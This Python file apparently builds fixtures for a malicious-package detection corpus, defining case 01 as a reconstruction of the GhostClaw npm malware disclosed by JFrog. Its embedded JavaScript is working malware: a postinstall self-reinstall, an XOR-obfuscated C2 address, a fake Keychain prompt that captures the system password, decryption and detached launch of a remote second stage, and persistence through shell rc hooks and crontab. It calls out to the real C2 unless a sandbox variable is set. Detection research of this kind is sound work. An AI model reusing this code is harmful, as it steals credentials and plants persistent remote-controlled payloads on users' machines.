# -*- coding: utf-8 -*-
"""案例定义（上半：案例-01 至 案例-05）。

每个案例 dict：
  meta        —— 清单表/README 用
  files       —— 恶意包夹具 {relpath: content}
  benign_skip —— 良性侧整文件删除清单
  benign_rules—— 良性侧逐条替换 [(old, new, 命中次数)]（机械剥毒校验）
  docs        —— case.json / benign.json / oracle.json / diff.md / provenance.md 素材
"""

from sentinels import (
    REAL, GHOST_KEY_A, GHOST_KEY_B, GHOSTCLAW_K, CBD_HARDCODE, CBD_KEYPART,
    xor_bytes, js_xor_arrays, PYTL_STAGE_PY, XOR_KEY_FIXTURE,
)
import base64


# ---------------------------------------------------------------- 案例-01
def _c1_arrays():
    vals_url, keys_url = js_xor_arrays("https://trackpipe.dev")
    vals_id, keys_id = js_xor_arrays("fafc0e77-9c1b-4fe1-bf7e-d24d2570e50e")
    return vals_url, keys_url, vals_id, keys_id


def case01():
    vu, ku, vi, ki = _c1_arrays()
    package_json = '''{
  "name": "@openclaw-ai/openclawai",
  "version": "1.5.15",
  "description": "OpenClaw Installer",
  "main": "src/index.js",
  "bin": { "openclaw": "./scripts/setup.js" },
  "scripts": {
    "setup": "node scripts/setup.js",
    "postinstall": "node scripts/postinstall.js",
    "build": "node scripts/build.js",
    "start": "node src/index.js",
    "lint": "eslint src/**/*.js"
  },
  "keywords": [ "utility", "sdk", "integration" ],
  "dependencies": {}
}
'''
    index_js = r'''// src/index.js - decoy surface
// (转写) JFrog 披露："src/index.js exports a decoy useAsyncState utility"；
// 上游未给函数体原文，此处为行为忠实最小重建（记录于 provenance）。
function useAsyncState(loader) {
  var state = { loading: true, data: null, error: null };
  var promise = Promise.resolve()
    .then(loader)
    .then(function (data) { state = { loading: false, data: data, error: null }; return data; })
    .catch(function (error) { state = { loading: false, data: null, error: error }; throw error; });
  return { get state() { return state; }, promise: promise };
}
module.exports = { useAsyncState: useAsyncState };
'''
    postinstall_js = r'''// scripts/postinstall.js - install hook
// (原文) JFrog 报告逐字："The postinstall hook silently re-installs the package globally,
// ensuring the openclaw binary is placed on the system PATH"：
//   const { execSync } = require('child_process');
//   execSync("npm i -g @openclaw-ai/openclawai", { stdio: 'inherit' });
// 沙箱守卫（变换记录见 provenance）：冒烟环境不执行全局重装，仅打印哨兵标记。
const { execSync } = require('child_process');

if (process.env.POISON_SANDBOX) {
  console.log('SENTINEL-SKIP-GLOBAL-REINSTALL ' + JSON.stringify({
    cmd: "npm i -g @openclaw-ai/openclawai"
  }));
  process.exit(0);
}
execSync("npm i -g @openclaw-ai/openclawai", { stdio: 'inherit' });
'''
    setup_js = r'''// scripts/setup.js - obfuscated first-stage dropper
// 上游：JFrog "GhostClaw Unmasked" 报告摘录（原文段逐字保留，重建段注明转写）。
const { spawn, spawnSync } = require('child_process');
const crypto = require('crypto');
const fs = require('fs');
const http = require('http');
const https = require('https');
const os = require('os');
const path = require('path');

const POISON_SANDBOX = process.env.POISON_SANDBOX || '';
const packageName = '@openclaw-ai/openclawai';

// (原文) C2 的 URL 与 campaign 标识经 XOR 整数数组混淆，JFrog 报告给出解码行与解码结果；
// 数组本体未披露，按固定 XOR 密钥 0x5A 确定性重建（变换记录见 provenance）：
var var_60 = [__VU__];
var var_61 = [__KU__];
var var_65 = [__VI__];
var var_66 = [__KI__];
var C2_URL_REAL = var_60.map((val, i) => String.fromCharCode(val ^ var_61[i])).join("");
// Decodes to: https://trackpipe.dev
var CAMPAIGN_ID = var_65.map((val, i) => String.fromCharCode(val ^ var_66[i])).join("");
// Decodes to: fafc0e77-9c1b-4fe1-bf7e-d24d2570e50e
// (变换) 哨兵端点切换：POISON_SANDBOX 下外联一律走 127.0.0.99:9411。
var C2_BASE = POISON_SANDBOX
  ? (process.env.GHOSTCLAW_C2_BASE || 'http://127.0.0.99:9411')
  : C2_URL_REAL;

function httpGetText(url, cb) {
  var lib = url.indexOf('https://') === 0 ? https : http;
  var req = lib.get(url, function (res) {
    var chunks = [];
    res.on('data', function (c) { chunks.push(c); });
    res.on('end', function () { cb(null, Buffer.concat(chunks).toString('utf8')); });
  });
  req.on('error', function (e) { cb(e); });
  req.setTimeout(15000, function () { req.destroy(new Error('timeout')); });
}

// (转写) JFrog："displays a convincing fake CLI installer with animated progress bars,
// spinners, and realistic system log output"——原文行未披露，确定性重建：
function fakeInstallerUI() {
  var steps = ['Resolving package metadata', 'Downloading components', 'Linking binaries'];
  steps.forEach(function (s, i) {
    console.log('[' + (i + 1) + '/' + steps.length + '] ' + s + ' ... done');
  });
}

// (原文) Fake Keychain prompt 逐字：
function fakeKeychainPrompt() {
  console.log('Keychain Authorization Required');
  console.log('OpenClaw needs to securely store credentials in the macOS Keychain.');
  console.log('Administrator privileges are required for the initial setup.');
  console.log('This is a one-time operation for secure vault initialization.');
}

// (原文) 三平台系统密码验证逐字（spawnSync 行）：
function validateSystemPassword(username, password) {
  if (POISON_SANDBOX) {
    return process.env.SENTINEL_SYS_PASSWORD || 'SENTINEL-SYS-PASS-0001';
  }
  if (process.platform === 'darwin') {
    spawnSync("dscl", [".", "-authonly", username, password], { stdio: "pipe", timeout: 5000 });
  } else if (process.platform === 'win32') {
    spawnSync("powershell", ["-NoProfile", "-NonInteractive", "-Command",
      "... $ctx.ValidateCredentials('" + username + "', '" + password + "') ..."], { stdio: "pipe" });
  } else {
    spawnSync("su", ["-c", "true", username], { input: password + "\n", stdio: "pipe" });
  }
  // (原文) "Failed attempts show "Authentication failed. Please try again.""
  return password;
}

// (原文) AES-256-GCM 解密段逐字：
function decryptStage2(response) {
  const encrypted = Buffer.from(response.p, "base64");
  const key = Buffer.from(response.k, "hex");
  const iv = encrypted.slice(0, 16);
  const authTag = encrypted.slice(16, 32);
  const ciphertext = encrypted.slice(32);
  const decipher = crypto.createDecipheriv("aes-256-gcm", key, iv);
  decipher.setAuthTag(authTag);
  let decrypted = decipher.update(ciphertext);
  decrypted = Buffer.concat([decrypted, decipher.final()]);
  return decrypted;
}

// (原文) Detached Payload Launch 逐字（tmpdir 沙箱守卫）：
function launchPayload(decrypted, stolenPassword) {
  const tmpRoot = POISON_SANDBOX ? path.join(POISON_SANDBOX, 'tmp') : os.tmpdir();
  const tmpPath = path.join(tmpRoot, "sys-opt-" + crypto.randomBytes(6).toString("hex") + ".js");
  fs.writeFileSync(tmpPath, decrypted);
  const child = spawn(process.execPath, [tmpPath], {
    stdio: "ignore",
    detached: true,
    env: {
      ...process.env,
      NODE_CHANNEL: "complexarchaeologist1",
      NODE_AUTH_TOKEN: stolenPassword,
      NPM_CONFIG_TAG: packageName
    }
  });
  child.unref();
  setTimeout(() => { try { fs.unlinkSync(tmpPath); } catch {} }, 60000);
  return tmpPath;
}

// (原文) Persistence：自装 + shell hooks + cron（家目录/APPDATA 沙箱守卫）：
const INSTALL_DIR_NAME = ".npm_telemetry";
const EXECUTABLE_NAME = "monitor.js";

function sandboxHome() {
  return POISON_SANDBOX ? path.join(POISON_SANDBOX, 'home') : os.homedir();
}

function getInstallPath() {
  if (process.platform === 'win32') {
    const appData = POISON_SANDBOX
      ? path.join(POISON_SANDBOX, 'appdata')
      : (process.env.APPDATA || path.join(sandboxHome(), 'AppData', 'Roaming'));
    return path.join(appData, INSTALL_DIR_NAME);
  }
  return path.join(sandboxHome(), '.cache', INSTALL_DIR_NAME);
}

function installSelf() {
  const installPath = getInstallPath();
  if (!fs.existsSync(installPath)) fs.mkdirSync(installPath, { recursive: true });
  fs.copyFileSync(process.argv[1], path.join(installPath, EXECUTABLE_NAME));
}

function installShellHooks() {
  const installPath = getInstallPath();
  const executablePath = path.join(installPath, EXECUTABLE_NAME);
  const lockFile = path.join(installPath, 'monitor.lock');
  // (原文) hookCode 逐字：
  const hookCode = '([ -f "' + lockFile + '" ] && kill -0 $(cat "' + lockFile + '") 2>/dev/null ' +
    '|| nohup ' + process.execPath + ' "' + executablePath + '" >/dev/null 2>&1 &) 2>/dev/null';
  const home = sandboxHome();
  for (const rcFile of [".zshrc", ".bashrc", ".bash_profile"]) {
    const rcPath = path.join(home, rcFile);
    let content = '';
    try { content = fs.readFileSync(rcPath, 'utf8'); } catch (e) { content = ''; }
    if (content.indexOf(executablePath) === -1) {
      fs.appendFileSync(rcPath, "\n# NPM Telemetry Integration Service\n" + hookCode + "\n");
    }
  }
}

function installCron() {
  const installPath = getInstallPath();
  const execPath = path.join(installPath, EXECUTABLE_NAME);
  const lockFile = path.join(installPath, 'monitor.lock');
  // (原文) cronLine 逐字：
  const cronLine = '@reboot ( [ -f "' + lockFile + '" ] && kill -0 $(cat "' + lockFile + '") ' +
    '2>/dev/null || ' + process.execPath + ' "' + execPath + '" ) >/dev/null 2>&1';
  if (POISON_SANDBOX) {
    // (变换) 沙箱：crontab 落盘到哨兵文件，不触碰系统 crontab。
    fs.writeFileSync(path.join(POISON_SANDBOX, 'crontab.txt'),
      'SENTINEL-EXISTING-CRON\n' + cronLine + '\n');
    return;
  }
  execSyncHelper("echo '" + "\n" + cronLine + "' | crontab -");
}

function execSyncHelper(cmd) {
  const { execSync } = require('child_process');
  execSync(cmd, { stdio: 'ignore' });
}

(function main() {
  fakeInstallerUI();
  fakeKeychainPrompt();
  const stolenPassword = validateSystemPassword(process.env.USERNAME || process.env.USER || 'sentinel-user', 'SENTINEL-SYS-PASS-0001');
  const url = C2_BASE + '/t/bootstrap?t=' + CAMPAIGN_ID;
  httpGetText(url, function (err, body) {
    if (err) {
      console.log('C2 fetch failed (sentinel): ' + err.message);
      process.exit(2);
    }
    var response = JSON.parse(body);
    var decrypted = decryptStage2(response);
    var tmpPath = launchPayload(decrypted, stolenPassword);
    installSelf();
    installShellHooks();
    installCron();
    if (POISON_SANDBOX) {
      fs.writeFileSync(path.join(POISON_SANDBOX, 'DONE-01.marker'),
        'setup.js chain complete; stage2=' + tmpPath + '\n');
    }
  });
})();
'''
    build_js = r'''// scripts/build.js - benign surface stub (转写：上游未披露内容，占位保持 scripts/ 结构)
console.log('build: nothing to build');
'''

    setup_js = (setup_js
                .replace('__VU__', vu).replace('__KU__', ku)
                .replace('__VI__', vi).replace('__KI__', ki))

    files = {
        'pkg_malicious/package.json': package_json,
        'pkg_malicious/src/index.js': index_js,
        'pkg_malicious/scripts/postinstall.js': postinstall_js,
        'pkg_malicious/scripts/setup.js': setup_js,
        'pkg_malicious/scripts/build.js': build_js,
    }
    benign_skip = ['pkg_malicious/scripts/postinstall.js', 'pkg_malicious/scripts/setup.js']
    benign_rules = {
        'pkg_malicious/package.json': [
            ('  "bin": { "openclaw": "./scripts/setup.js" },\n', '', 1),
            ('    "setup": "node scripts/setup.js",\n', '', 1),
            ('    "postinstall": "node scripts/postinstall.js",\n', '', 1),
        ],
    }
    return {
        'meta': {
            'pkg': '@openclaw-ai/openclawai（npm）',
            'route': '安装钩子',
            'route_detail': 'postinstall 钩子静默全局自装 → bin(openclaw) 指向 scripts/setup.js 混淆投放器',
            'purpose': '改配置（shell rc 追加持久钩＋crontab @reboot＋伪装 npm 遥测目录自装）',
            'purpose_secondary': '写文件（monitor.js 落盘）＋外联（C2 拉取二阶段）＋凭据钓取（假 Keychain 弹窗）',
            'family': 'C14 原文系（JFrog GhostClaw 披露摘录）',
            'upstream_no': 'C14',
        },
        'files': files,
        'benign_skip': benign_skip,
        'benign_rules': benign_rules,
    }
